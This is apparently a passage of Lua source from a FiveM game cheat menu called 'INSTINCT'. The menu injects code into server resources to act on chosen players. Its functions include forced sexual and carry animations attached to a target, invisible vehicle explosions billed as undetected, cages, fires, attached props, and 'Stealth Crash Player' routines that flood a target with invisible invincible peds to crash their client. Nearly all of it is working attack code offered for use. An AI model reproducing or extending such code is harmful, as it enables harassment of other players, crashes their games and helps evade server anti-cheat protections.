                                                    while not HasAnimDictLoaded(dict) do SafeRunNative(Wait, 0) end

                                                    SafeRunNative(AttachEntityToEntity, PlayerPedId(), targetPed, 0, 0.35, 0.08, 0.63, 0.5, 0.5, 180, false, false, false, false, 2, false)
                                                    SafeRunNative(TaskPlayAnim, PlayerPedId(), "nm", "firemans_carry", 8.0, -8.0, 100000, 33, 0, false, false, false)
                                                    
                                                    TrollingActive = true
                                                    while TrollingActive do
                                                        SafeRunNative(Wait, 1000)
                                                        if not DoesEntityExist(targetPed) or IsEntityDead(targetPed) then
                                                            TrollingActive = false
                                                            break
                                                        end
                                                    end
                                                    SafeRunNative(DetachEntity, playerPed, true, false)
                                                    SafeRunNative(ClearPedTasks, playerPed)
                                                end)
                                            ]], tonumber(targetId)))
                                        elseif actionName == "Piggy Back" then
                                            executeCode("any", string.format([[
                                                SafeRunNative(CreateThread, function()
                                                    local targetId = %d
                                                    local playerPed = PlayerPedId()
                                                    local pIndex = GetPlayerFromServerId(targetId)
                                                    if pIndex == -1 then return end
                                                    local targetPed = GetPlayerPed(pIndex)
                                                    
                                                    if not DoesEntityExist(targetPed) or targetPed == playerPed then return end

                                                    local dict = "anim@arena@celeb@flat@paired@no_props@"
                                                    RequestAnimDict(dict)
                                                    while not HasAnimDictLoaded(dict) do SafeRunNative(Wait, 0) end

                                                    SafeRunNative(AttachEntityToEntity, PlayerPedId(), targetPed, 0, 0.0, -0.25, 0.45, 0.5, 0.5, 180, false, false, false, false, 2, false)
                                                    SafeRunNative(TaskPlayAnim, PlayerPedId(), "anim@arena@celeb@flat@paired@no_props@", "piggyback_c_player_b", 8.0, -8.0, 1000000, 33, 0, false, false, false)

                                                    TrollingActive = true
                                                    while TrollingActive do
                                                        SafeRunNative(Wait, 1000)
                                                        if not DoesEntityExist(targetPed) or IsEntityDead(targetPed) then
                                                            TrollingActive = false
                                                            break
                                                        end
                                                    end
                                                    SafeRunNative(DetachEntity, playerPed, true, false)
                                                    SafeRunNative(ClearPedTasks, playerPed)
                                                end)
                                            ]], tonumber(targetId)))
                                        elseif actionName == "Pasan" then
                                            executeCode("any", string.format([[
                                                SafeRunNative(CreateThread, function()
                                                    local targetId = %d
                                                    local playerPed = PlayerPedId()
                                                    local pIndex = GetPlayerFromServerId(targetId)
                                                    if pIndex == -1 then return end
                                                    local targetPed = GetPlayerPed(pIndex)
                                                    
                                                    if not DoesEntityExist(targetPed) or targetPed == playerPed then return end

                                                    local dict = "anim@heists@fleeca_bank@hostages@intro"
                                                    RequestAnimDict(dict)
                                                    while not HasAnimDictLoaded(dict) do SafeRunNative(Wait, 0) end

                                                    SafeRunNative(AttachEntityToEntity, PlayerPedId(), targetPed, 0, 0.0, -0.25, 0.45, 0.5, 0.5, 180, false, false, false, false, 2, false)
                                                    SafeRunNative(TaskPlayAnim, PlayerPedId(), "anim@heists@fleeca_bank@hostages@intro", "intro_loop_ped_a", 8.0, -8.0, 1000000, 33, 0, false, false, false)

                                                    TrollingActive = true
                                                    while TrollingActive do
                                                        SafeRunNative(Wait, 1000)
                                                        if not DoesEntityExist(targetPed) or IsEntityDead(targetPed) then
                                                            TrollingActive = false
                                                            break
                                                        end
                                                    end
                                                    SafeRunNative(DetachEntity, playerPed, true, false)
                                                    SafeRunNative(ClearPedTasks, playerPed)
                                                end)
                                            ]], tonumber(targetId)))
                                        elseif actionName == "Blow Driver" then
                                            executeCode("any", string.format([[
                                                SafeRunNative(CreateThread, function()
                                                    local targetId = %d
                                                    local playerPed = PlayerPedId()
                                                    local pIndex = GetPlayerFromServerId(targetId)
                                                    if pIndex == -1 then return end
                                                    local targetPed = GetPlayerPed(pIndex)
                                                    
                                                    if not DoesEntityExist(targetPed) or targetPed == playerPed then return end

                                                    local dict = "mini@prostitutes@sexnorm_veh"
                                                    RequestAnimDict(dict)
                                                    while not HasAnimDictLoaded(dict) do SafeRunNative(Wait, 0) end

                                                    SafeRunNative(AttachEntityToEntity, playerPed, targetPed, 11816, 0.25, 0.25, 0.0, 0.0, 0.0, 90.0, false, false, false, false, 2, true)
                                                    SafeRunNative(TaskPlayAnim, playerPed, dict, "bj_loop_prostitute", 8.0, -8.0, -1, 33, 0, false, false, false)
                                                    
                                                    TrollingActive = true
                                                    while TrollingActive do
                                                        SafeRunNative(Wait, 1000)
                                                        if not DoesEntityExist(targetPed) or IsEntityDead(targetPed) then
                                                            TrollingActive = false
                                                            break
                                                        end
                                                    end
                                                    SafeRunNative(DetachEntity, playerPed, true, false)
                                                    SafeRunNative(ClearPedTasks, playerPed)
                                                end)
                                            ]], tonumber(targetId)))
                                        end
                                        -- Add other elseif actionName == "..." then blocks here
                                    end

                                    self:Notify("success", "INSTINCT", "Action: " .. tostring(actionName) .. " started!", 3000)
                                else
                                    executeCode("any", [[
                                        TrollingActive = false
                                        SafeRunNative(DetachEntity, PlayerPedId(), true, false)
                                        SafeRunNative(ClearPedTasks, PlayerPedId())
                                    ]])
                                end
                            end
                        },
                    }
                },
                {
                    label = "Risky",
                    tabs = {
                        { icon = "", type = "scrollable", value = 1, values = { "Method 1", "Method 2", "Method 3"}, label = "Explode Player",
                            onSelect = function(value)
                                local targetPlayers = {}
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayers[#targetPlayers + 1] = serverId
                                    end
                                end

                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select a player to do this!", 3000)
                                    return
                                end

                                
                                if value == "Method 1" then
                                    for _, playerId in ipairs(targetPlayers) do
                                        MachoHookNative(0x6ADAABD3068C5235, function(ped)
                                            return false, true
                                        end)
                                        MachoInjectResource(targetRes, [[
                                            CreateThread(function()
                                                local targetId = tonumber(]] .. playerId .. [[)
                                                local targetPlayer = GetPlayerFromServerId(targetId)
                                                if targetPlayer == -1 then return end
                                                local ped = GetPlayerPed(targetPlayer)
                                                if not DoesEntityExist(ped) then return end
                                                local coords = GetEntityCoords(ped)
                                                local model = GetHashKey("sultan")
                                                RequestModel(model)
                                                while not HasModelLoaded(model) do
                                                    Wait(0)
                                                end
                                                local veh = CreateVehicle(model, coords.x, coords.y + 10, coords.z, 0.0, true, false)
                                                SetEntityVisible(veh, false, false)
                                                AddVehiclePhoneExplosiveDevice(veh)
                                                Wait(1000)
                                                SetEntityCoords(veh, GetEntityCoords(ped), true, true, true)
                                                Wait(100)
                                                DetonateVehiclePhoneExplosiveDevice(veh)
                                                NetworkRequestControlOfEntity(veh)
                                                Wait(400)
                                                DeleteEntity(veh)
                                            end)
                                        ]])
                                    end
                                elseif value == "Method 2" then
                                    for _, playerId in ipairs(targetPlayers) do
                                        MachoInjectResource(targetRes, [[
                                            CreateThread(function()
                                                local targetId = tonumber(]] .. playerId .. [[)
                                                local targetPlayer = GetPlayerFromServerId(targetId)
                                                if targetPlayer == -1 then return end
                                                local ped = GetPlayerPed(targetPlayer)
                                                if not DoesEntityExist(ped) then return end

                                                local veh = GetHashKey("volatus")
                                                RequestModel(veh)
                                                while not HasModelLoaded(veh) do
                                                    Wait(0)
                                                end

                                                local coords = GetEntityCoords(ped)
                                                local vehh = CreateVehicle(veh, coords.x, coords.y, coords.z + 30 , 0.0, true, true)
                                                Wait(1000)
                                                SetEntityVisible(vehh, false, false)
                                                SetVehicleEngineHealth(vehh, -4000.0)
                                                SetVehicleBodyHealth(vehh, 0.0)
                                                SetVehicleFuelLevel(vehh, 1000.0)
                                                SetEntityVelocity(vehh, 0.0, 0.0, -80.0)
                                                Wait(400)
                                                DeleteEntity(vehh)
                                            end)
                                        ]])
                                    end
                                elseif value == "Method 3" then
                                    for _, playerId in ipairs(targetPlayers) do
                                        MachoInjectResource(targetRes, [[
                                            CreateThread(function()
                                                local targetId = tonumber(]] .. playerId .. [[)
                                                local targetPlayer = GetPlayerFromServerId(targetId)
                                                if targetPlayer == -1 then return end
                                                local ped = GetPlayerPed(targetPlayer)
                                                if not DoesEntityExist(ped) then return end
                                                local coords = GetEntityCoords(ped)
                                                local model = "prop_aircon_m_04"
                                                RequestModel(model)
                                                while not HasModelLoaded(model) do Wait(0) end
                                                
                                                local obj = CreateObjectNoOffset(model, coords.x, coords.y, coords.z - 1.0, true, true, false)
                                                if not DoesEntityExist(obj) then return end
                                                
                                                NetworkRegisterEntityAsNetworked(obj)
                                                local netId = ObjToNet(obj)
                                                SetNetworkIdExistsOnAllMachines(netId, true)
                                                SetNetworkIdCanMigrate(netId, true)
                                                
                                                PlaceObjectOnGroundProperly(obj)
                                                SetEntityVisible(obj, false, false)
                                                SetEntityCollision(obj, false, false)
                                                FreezeEntityPosition(obj, true)
                                                
                                                local pos = GetEntityCoords(obj)
                                                local fireIds = {}
                                                local offsets = {
                                                    {0.0, 0.0, 0.0},
                                                    {0.35, 0.0, 0.0},
                                                    {-0.35, 0.0, 0.0},
                                                    {0.0, 0.35, 0.0},
                                                    {0.0, -0.35, 0.0},
                                                }
                                                
                                                for i=1, #offsets do
                                                    local off = offsets[i]
                                                    local id = StartScriptFire(pos.x + off[1], pos.y + off[2], pos.z + off[3], 25, false)
                                                    if id and id ~= -1 then
                                                        fireIds[#fireIds+1] = id
                                                    end
                                                end
                                                
                                                local entFire = StartEntityFire(obj)
                                                
                                                local timeout = GetGameTimer() + 10000
                                                while GetGameTimer() < timeout and DoesEntityExist(obj) do
                                                    Wait(200)
                                                end
                                                
                                                for i=1, #fireIds do
                                                    RemoveScriptFire(fireIds[i])
                                                end
                                                
                                                if entFire and entFire ~= -1 then
                                                    RemoveScriptFire(entFire)
                                                end
                                                StopEntityFire(obj)
                                                
                                                if DoesEntityExist(obj) then
                                                    DeleteObject(obj)
                                                end
                                                
                                                SetModelAsNoLongerNeeded(model)
                                            end)
                                        ]])
                                    end
                                end
                            end
                        },
                        { type = "button", label = "Silent Explosion", desc = 'Explode player completely UD.',
                            onSelect = function()
                                local targetPlayers = {}
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayers[#targetPlayers + 1] = serverId
                                    end
                                end

                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select a player to do this!", 3000)
                                    return
                                end

                                local targetID = tonumber(targetPlayers[1])

                                MachoInjectResource(targetSafeRes, string.format([[
                                    local ped = GetPlayerPed(GetPlayerFromServerId(%d))
                                    local coords = GetEntityCoords(ped)
                                    local model = GetHashKey("sultan")
                                    RequestModel(model)
                                    while not HasModelLoaded(model) do
                                        Wait(0)
                                    end
                                    local veh = CreateVehicle(model, coords.x, coords.y + 10, coords.z, 0.0, false, false)
                                    SetEntityVisible(veh,false,false)
                                    SetEntityAsNoLongerNeeded(veh)
                                    SetEntityVisible(veh,false,false)
                                    SetVehicleAsNoLongerNeeded(veh)
                                    SetEntityVisible(veh,false,false)
                                    Wait(1000)
                                    SetEntityCoords(veh, GetEntityCoords(ped) ,true, true, true)
                                    Wait(100)
                                    NetworkExplodeVehicle(veh, true, true, true)
                                    Wait(200)
                                    NetworkRequestControlOfEntity(veh)
                                    DeleteEntity(veh)
                                ]], targetID))
                            end
                        },
                        { type = "button", label = "Cage Player", desc = 'This will cage the target.',
                            onSelect = function()
                                local targetPlayers = {}
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayers[#targetPlayers + 1] = serverId
                                    end
                                end

                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select a player to do this!", 3000)
                                    return
                                end

                                local targetID = tonumber(targetPlayers[1])

                                MachoInjectResource(targetSafeRes, string.format([[
                                    Citizen.CreateThread(function()
                                        local awidaowdhoa = {
                                            ["GetHashKey"] = GetHashKey,
                                            ["RequestModel"] = RequestModel,
                                            ["GetGameTimer"] = GetGameTimer,
                                            ["HasModelLoaded"] = HasModelLoaded,
                                            ["Wait"] = Citizen.Wait,
                                            ["GetActivePlayers"] = GetActivePlayers,
                                            ["GetPlayerServerId"] = GetPlayerServerId,
                                            ["GetPlayerPed"] = GetPlayerPed,
                                            ["DoesEntityExist"] = DoesEntityExist,
                                            ["GetEntityCoords"] = GetEntityCoords,
                                            ["CreateObject"] = CreateObject,
                                            ["SetEntityAsMissionEntity"] = SetEntityAsMissionEntity,
                                            ["FreezeEntityPosition"] = FreezeEntityPosition,
                                            ["AttachEntityToEntity"] = AttachEntityToEntity,
                                            ["SetModelAsNoLongerNeeded"] = SetModelAsNoLongerNeeded
                                        }

                                        local sid = %d
                                        local modelName = "prop_container_ld_pu"
                                        local model = awidaowdhoa["GetHashKey"](modelName)

                                        awidaowdhoa["RequestModel"](model)
                                        local timeout = awidaowdhoa["GetGameTimer"]() + 5000
                                        while not awidaowdhoa["HasModelLoaded"](model) and awidaowdhoa["GetGameTimer"]() < timeout do
                                            awidaowdhoa["Wait"](10)
                                        end
                                        
                                        if not awidaowdhoa["HasModelLoaded"](model) then return end

                                        local function getPedBySid(s)
                                            for _, pid in ipairs(awidaowdhoa["GetActivePlayers"]()) do
                                                if awidaowdhoa["GetPlayerServerId"](pid) == s then 
                                                    return awidaowdhoa["GetPlayerPed"](pid) 
                                                end
                                            end
                                            return 0
                                        end

                                        local targetPed = getPedBySid(sid)
                                        if targetPed ~= 0 and awidaowdhoa["DoesEntityExist"](targetPed) then
                                            local coords = awidaowdhoa["GetEntityCoords"](targetPed)
                                            local obj = awidaowdhoa["CreateObject"](model, coords.x, coords.y, coords.z - 1.0, true, true, false)
                                            
                                            if obj ~= 0 and awidaowdhoa["DoesEntityExist"](obj) then
                                                awidaowdhoa["SetEntityAsMissionEntity"](obj, true, true)
                                                awidaowdhoa["FreezeEntityPosition"](obj, true)
                                            end
                                        end
                                        awidaowdhoa["SetModelAsNoLongerNeeded"](model)
                                    end)
                                ]], targetID))
                                self:Notify("success", "INSTINCT", "Attempting to cage Player", 5000)
                            end
                        },
                        { type = "divider", label = "Ped Options" },
                        { type = "button", label = "Clone Player",
                            onSelect = function()
                                local targetPlayers = {}
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayers[#targetPlayers + 1] = serverId
                                    end
                                end

                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select a player to do this!", 3000)
                                    return
                                end

                                self:HandleClonePlayer(targetPlayers)
                                self:Notify("success", "INSTINCT", "Cloned Player", 5000)
                            end
                        },
                        { type = "button", label = "Attack Clone Player",
                            onSelect = function()
                                local targetPlayers = {}
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayers[#targetPlayers + 1] = serverId
                                    end
                                end

                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select a player to do this!", 3000)
                                    return
                                end

                                self:HandleAttackClonePlayer(targetPlayers)
                                self:Notify("success", "INSTINCT", "Cloned Player", 5000)
                            end
                        },
                        { type = "divider", label = "Object Options" },
                        {
                            type = "scrollable",
                            label = "Attach Prop",
                            scrollType = "onEnter",
                            value = 1,
                            values = {
                                "prop_barrel_02a", "prop_cone_float_1", "prop_chair_01a", "prop_boombox_01",
                                "prop_tool_broom", "prop_golf_ball", "prop_laptop_01a", "prop_trafficcone_01a",
                                "prop_pizza_box_01", "prop_mb_cargo_01a", "prop_ld_crate_01a", "prop_ld_fueldoor",
                                "prop_ld_greenscreen_01", "prop_ld_shovel", "prop_snow_bottle", "prop_snow_locker_01",
                                "prop_dummy_01", "prop_dummy_02"
                            },
                            onSelect = function(value)
                                local targetPlayers = {}
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayers[#targetPlayers + 1] = serverId
                                    end
                                end

                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select at least one player!", 3000)
                                    return
                                end

                                function INSTINCT:GetSelectedObjectModel()
                                    return value
                                end

                                INSTINCT:SpawnSelectedObject(targetPlayers)

                                self:Notify("success", "INSTINCT", "Spawned object '" .. tostring(value) .. "' for " .. #targetPlayers .. " player(s).", 5000)
                            end
                        },
                        {
                            type = "scrollable",
                            label = "Attach Furniture",
                            scrollType = "onEnter",
                            value = 1,
                            values = {
                                "prop_table_01", "prop_table_02", "prop_table_03", "prop_chair_02",
                                "prop_chair_03", "prop_chair_04a", "prop_sofa_01", "prop_sofa_02",
                                "prop_sofa_03", "prop_bed_01", "prop_bed_02", "prop_lamp_01",
                                "prop_lamp_02", "prop_lamp_03", "prop_couch_01", "prop_couch_02",
                                "prop_tv_01", "prop_tv_02", "prop_tv_03", "prop_computer_01",
                                "prop_computer_02", "prop_monitor_01", "prop_monitor_02"
                            },
                            onSelect = function(value)
                                local targetPlayers = {}
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayers[#targetPlayers + 1] = serverId
                                    end
                                end

                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select at least one player!", 3000)
                                    return
                                end

                                function INSTINCT:GetSelectedObjectModel()
                                    return value
                                end

                                INSTINCT:SpawnSelectedObject(targetPlayers)
                            end
                        },
                        {
                            type = "scrollable",
                            label = "Attach Misc",
                            scrollType = "onEnter",
                            value = 1,
                            values = {
                                "prop_beer_bottle", "prop_soda_cup", "prop_papercup_01", "prop_cup_coffee_01",
                                "prop_champ_flute", "prop_cs_burger_01", "prop_cs_burger_02", "prop_cs_hotdog_01",
                                "prop_cs_pizza_01", "prop_cs_sandwich_01", "prop_cs_juice_01"
                            },
                            onSelect = function(value)
                                local targetPlayers = {}
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayers[#targetPlayers + 1] = serverId
                                    end
                                end

                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select at least one player!", 3000)
                                    return
                                end

                                function INSTINCT:GetSelectedObjectModel()
                                    return value
                                end

                                INSTINCT:SpawnSelectedObject(targetPlayers)

                                self:Notify("success", "INSTINCT", "Spawned object '" .. tostring(value) .. "' for " .. #targetPlayers .. " player(s).", 5000)
                            end
                        },
                        {
                            type = "scrollable",
                            label = "Attach Object",
                            scrollType = "onEnter",
                            value = 1,
                            values = {
                                "p_ferris_wheel_amo_l", "p_ferris_wheel_amo_l2", "p_ferris_wheel_amo_p", "prop_gas_tank_02a"
                            },
                            onSelect = function(value)
                                local targetPlayers = {}
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayers[#targetPlayers + 1] = serverId
                                    end
                                end

                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select at least one player!", 3000)
                                    return
                                end

                                function INSTINCT:GetSelectedObjectModel()
                                    return value
                                end

                                INSTINCT:SpawnSelectedObject(targetPlayers)

                                self:Notify("success", "INSTINCT", "Spawned object '" .. tostring(value) .. "' for " .. #targetPlayers .. " player(s).", 5000)
                            end
                        },
                        {
                            type = "scrollable",
                            label = "Attach Location",
                            scrollType = "onEnter",
                            value = 1,
                            values = {"City", "Docks", "Playa Vista", "Mountain", "Pink Cage", "Vespucci", "Mega Mall"},
                            onSelect = function(value)
                                local targetPlayers = {}
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayers[#targetPlayers + 1] = serverId
                                    end
                                end

                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select at least one player!", 3000)
                                    return
                                end
                                local mapValues = {
                                    ["City"] = "dt1_lod_slod3",
                                    ["Docks"] = "id2_lod_slod4",
                                    ["Playa Vista"] = "kt1_lod_slod4",
                                    ["Mountain"] = "ch2_lod_slod3",
                                    ["Pink Cage"] = "hw1_lod_slod4",
                                    ["Vespucci"] = "kt1_lod_slod4",
                                    ["Mega Mall"] = "sc1_lod_slod4"
                                }
                                local mapHash = mapValues[value]
                                function INSTINCT:GetSelectedObjectModel()
                                    return mapHash
                                end

                                INSTINCT:SpawnSelectedObject(targetPlayers)

                                self:Notify("success", "INSTINCT", "Attach Location for " .. #targetPlayers .. " player(s).", 5000)
                            end
                        },
                        {
                            type = "scrollable",
                            label = "Spawn Object",
                            scrollType = "onEnter",
                            value = 1,
                            values = {"p_ferris_wheel_amo_l", "p_ferris_wheel_amo_l2", "p_ferris_wheel_amo_p", "prop_gas_tank_02a", "xs_propint2_building_base_01", "ar_prop_ar_neon_gate8x_02a", "sr_prop_stunt_tube_xs_02a", "xs_terrain_set_dyst_01_grnd", "xs_prop_arena_goal", "xs_propint3_waste_01_statues"},
                            onSelect = function(value)
                                local targetPlayers = {}
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayers[#targetPlayers + 1] = serverId
                                    end
                                end

                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select at least one player!", 3000)
                                    return
                                end

                                function INSTINCT:GetSelectedObjectModel()
                                    return value
                                end

                                INSTINCT:SpawnSelectedObjects(targetPlayers)

                                self:Notify("success", "INSTINCT", "Spawned object '" .. tostring(value) .. "' for " .. #targetPlayers .. " player(s).", 5000)
                            end
                        },
                        {
                            type = "scrollable",
                            label = "Spawn Location",
                            scrollType = "onEnter",
                            value = 1,
                            values = {"City", "Docks", "Playa Vista", "Mountain", "Pink Cage", "Vespucci", "Mega Mall"},
                            onSelect = function(value)
                                local targetPlayers = {}
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayers[#targetPlayers + 1] = serverId
                                    end
                                end

                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select at least one player!", 3000)
                                    return
                                end
                                local mapValues = {
                                    ["City"] = "dt1_lod_slod3",
                                    ["Docks"] = "id2_lod_slod4",
                                    ["Playa Vista"] = "kt1_lod_slod4",
                                    ["Mountain"] = "ch2_lod_slod3",
                                    ["Pink Cage"] = "hw1_lod_slod4",
                                    ["Vespucci"] = "kt1_lod_slod4",
                                    ["Mega Mall"] = "sc1_lod_slod4"
                                }
                                local mapHash = mapValues[value]
                                function INSTINCT:GetSelectedObjectModel()
                                    return mapHash
                                end

                                INSTINCT:SpawnSelectedObjects(targetPlayers)

                                self:Notify("success", "INSTINCT", "Attach Location for " .. #targetPlayers .. " player(s).", 5000)
                            end
                        },
                        { type = "divider", label = "Crash Options" },
                        {
                            type = "button",
                            label = "Crash Player (Sky)",
                            onSelect = function()
                                local targetPlayers = {}
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayers[#targetPlayers + 1] = serverId
                                    end
                                end

                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select a player first!", 3000)
                                    return
                                end

                                for _, playerId in ipairs(targetPlayers) do
                                    MachoInjectResource('monitor', string.format([[
                                        local isSpawning = false
                                        local function SpawnPedsAtPlayer()
                                            if isSpawning then return end 
                                            isSpawning = true

                                            local selectedPlayerID = %d
                                            if selectedPlayerID then
                                                local playerPed = PlayerPedId() 
                                                local targetPed = GetPlayerPed(GetPlayerFromServerId(selectedPlayerID))
                                        
                                                if DoesEntityExist(targetPed) and targetPed ~= playerPed then
                                                    local originalCoords = GetEntityCoords(playerPed)
                                                    local targetCoords = GetEntityCoords(targetPed) 
                                                
                                                    SetEntityCoords(playerPed, targetCoords.x, targetCoords.y, targetCoords.z + 600.0, false, false, false, true)
                                                    FreezeEntityPosition(playerPed, true)
                                                    TaskParachute(playerPed, false, true)

                                                    Citizen.Wait(1000)

                                                    local spawnedPeds = {}
                                                    local pedModel = GetHashKey('player_zero')
                                                    RequestModel(pedModel)
                                                    local maxWaitTime = 5000 
                                                    local startTime = GetGameTimer()
                                                    
                                                    while not HasModelLoaded(pedModel) and (GetGameTimer() - startTime) < maxWaitTime do
                                                        Citizen.Wait(50)
                                                    end

                                                    if HasModelLoaded(pedModel) then
                                                        for i = 0, 10 do
                                                            targetPed = GetPlayerPed(GetPlayerFromServerId(selectedPlayerID))
                                                            if DoesEntityExist(targetPed) then
                                                                local coords = GetEntityCoords(targetPed) 
                                                                for j = 1, 5 do
                                                                    local ped = CreatePed(21, pedModel, coords.x, coords.y, coords.z, 0, true, false)
                                                                    if DoesEntityExist(ped) then
                                                                        table.insert(spawnedPeds, ped)
                                                                    end
                                                                end
                                                            end
                                                            Citizen.Wait(50) 
                                                        end
                                                    
                                                        SetModelAsNoLongerNeeded(pedModel)
                                                    else
                                                        FreezeEntityPosition(playerPed, false)
                                                        isSpawning = false
                                                        return
                                                    end

                                                    local targetCurrentCoords = GetEntityCoords(targetPed)
                                                    local playerCurrentCoords = GetEntityCoords(playerPed)
                                                    local dx = targetCurrentCoords.x - playerCurrentCoords.x
                                                    local dy = targetCurrentCoords.y - playerCurrentCoords.y
                                                    local heading = math.deg(math.atan2(dy, dx)) - 90.0 
                                                    SetEntityHeading(playerPed, heading)

                                                    Citizen.CreateThread(function()
                                                        Citizen.Wait(3000) 
                                                        for _, ped in ipairs(spawnedPeds) do
                                                            if DoesEntityExist(ped) and not IsPedAPlayer(ped) then
                                                                SetEntityAsNoLongerNeeded(ped)
                                                                DeleteEntity(ped)
                                                            end
                                                        end
                                                        Citizen.Wait(2000) 
                                                        local returnGroundZ
                                                        local foundGround, z = GetGroundZFor_3dCoord(originalCoords.x, originalCoords.y, originalCoords.z + 2.0)
                                                        if foundGround then
                                                            returnGroundZ = z
                                                        else
                                                            returnGroundZ = originalCoords.z 
                                                        end
                                                        SetEntityCoords(playerPed, originalCoords.x, originalCoords.y, returnGroundZ, false, false, false, true)
                                                        FreezeEntityPosition(playerPed, false) 
                                                        isSpawning = false 
                                                    end)
                                                else
                                                    isSpawning = false 
                                                end
                                            else
                                                isSpawning = false 
                                            end
                                        end
                                        SpawnPedsAtPlayer()
                                    ]], playerId))
                                end

                                self:Notify("success", "INSTINCT", "Attempted Crash Players on " .. #targetPlayers .. " player(s).", 4000)
                            end
                        },
                        {
                            type = "button",
                            label = "Stealth Crash Player",
                            onSelect = function()
                                local targetPlayers = {}
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayers[#targetPlayers + 1] = serverId
                                    end
                                end

                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select a player first!", 3000)
                                    return
                                end

                                for _, playerId in ipairs(targetPlayers) do
                                    MachoInjectResource('monitor', string.format([[
                                        local isSpawning = false
                                        local hasRun = false

                                        function ForceDeleteAllPeds(spawnedPeds, pedModel)
                                            for _, ped in ipairs(spawnedPeds) do
                                                if DoesEntityExist(ped) then
                                                    DeleteEntity(ped)
                                                end
                                            end
                                            if pedModel then
                                                SetModelAsNoLongerNeeded(pedModel)
                                            end
                                        end

                                        function SpawnPedsAtPlayer2()
                                            if isSpawning or hasRun then return end
                                            isSpawning = true
                                            hasRun = true

                                            local playerPed = PlayerPedId()
                                            local selectedPlayer = %d

                                            if selectedPlayer == -1 then
                                                isSpawning = false
                                                hasRun = false
                                                return
                                            end

                                            local targetPed = GetPlayerPed(GetPlayerFromServerId(selectedPlayer))

                                            if DoesEntityExist(targetPed) and targetPed ~= playerPed then
                                                local pedModel = GetHashKey("cs_wade")
                                                RequestModel(pedModel)
                                                while not HasModelLoaded(pedModel) do
                                                    Citizen.Wait(100)
                                                end

                                                local spawnedPeds = {}
                                                local maxPedsPerBatch = 5
                                                local maxIterations = 22

                                                for i = 0, maxIterations - 1 do
                                                    targetPed = GetPlayerPed(GetPlayerFromServerId(selectedPlayer))
                                                    if not DoesEntityExist(targetPed) then
                                                        ForceDeleteAllPeds(spawnedPeds, pedModel)
                                                        break
                                                    end

                                                    local coords = GetEntityCoords(targetPed)
                                                    if not coords then
                                                        ForceDeleteAllPeds(spawnedPeds, pedModel)
                                                        break
                                                    end

                                                    for j = 1, maxPedsPerBatch do
                                                        local offsetX = math.random(-3.0, 3.0)
                                                        local offsetY = math.random(-3.0, 3.0)
                                                        local foundGround, groundZ = GetGroundZFor_3dCoord(coords.x + offsetX, coords.y + offsetY, coords.z + 2.0)
                                                        local spawnZ = foundGround and groundZ or coords.z
                                                        local ped = CreatePed(28, pedModel, coords.x + offsetX, coords.y + offsetY, spawnZ, math.random(0, 360), true, false)
                                                        if DoesEntityExist(ped) then
                                                            SetEntityAlpha(ped, 0, false)
                                                            SetEntityVisible(ped, false, false)
                                                            FreezeEntityPosition(ped, true)
                                                            SetEntityCompletelyDisableCollision(ped, false, false)
                                                            SetEntityCollision(ped, false, false)
                                                            SetEntityNoCollisionEntity(ped, playerPed, true)
                                                            SetEntityNoCollisionEntity(playerPed, ped, true)
                                                            SetEntityNoCollisionEntity(ped, ped, true)
                                                            SetPedConfigFlag(ped, 292, true)
                                                            SetPedConfigFlag(ped, 301, true)
                                                            SetPedConfigFlag(ped, 128, true)
                                                            SetPedConfigFlag(ped, 287, true)
                                                            SetEntityCanBeDamaged(ped, false)
                                                            SetEntityInvincible(ped, true)
                                                            SetEntityProofs(ped, true, true, true, true, true, true, true, true)
                                                            SetPedCanRagdoll(ped, false)
                                                            SetPedCanRagdollFromPlayerImpact(ped, false)
                                                            SetPedConfigFlag(ped, 17, true)
                                                            SetPedConfigFlag(ped, 297, true)
                                                            SetPedConfigFlag(ped, 281, true)
                                                            SetPedConfigFlag(ped, 435, true)
                                                            SetPedConfigFlag(ped, 430, true)
                                                            SetPedConfigFlag(ped, 223, true)
                                                            SetPedConfigFlag(ped, 229, true)
                                                            SetPedConfigFlag(ped, 149, true)
                                                            SetBlockingOfNonTemporaryEvents(ped, true)
                                                            SetPedFleeAttributes(ped, 0, false)
                                                            SetPedCombatAttributes(ped, 46, false)
                                                            SetPedCombatAttributes(ped, 5, false)
                                                            SetPedCombatAttributes(ped, 17, false)
                                                            SetPedCombatAttributes(ped, 0, false)
                                                            SetPedCombatAbility(ped, 0)
                                                            SetPedCombatRange(ped, 0)
                                                            SetPedCombatMovement(ped, 0)
                                                            SetPedAsEnemy(ped, false)
                                                            DisablePedPainAudio(ped, true)
                                                            SetPedMute(ped)
                                                            SetAudioFlag("DisablePedSpeech", true)
                                                            StopPedSpeaking(ped, true)
                                                            SetPedSeeingRange(ped, 0.0)
